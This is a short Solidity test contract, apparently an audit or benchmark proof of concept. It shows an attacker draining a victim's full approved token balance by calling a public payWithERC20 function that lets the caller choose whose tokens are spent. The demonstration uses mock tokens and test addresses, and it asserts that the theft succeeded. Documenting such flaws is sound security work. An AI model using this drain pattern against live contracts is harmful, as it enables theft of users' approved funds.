// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 1_000e18;

        // Admin enables the payment token as normal protocol configuration.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);

        // Victim holds tokens and approves the protocol with max allowance.
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register watched accounts before the attack transfer.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        // Attacker drains the victim's entire balance through public payWithERC20.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive funds");
    }
}
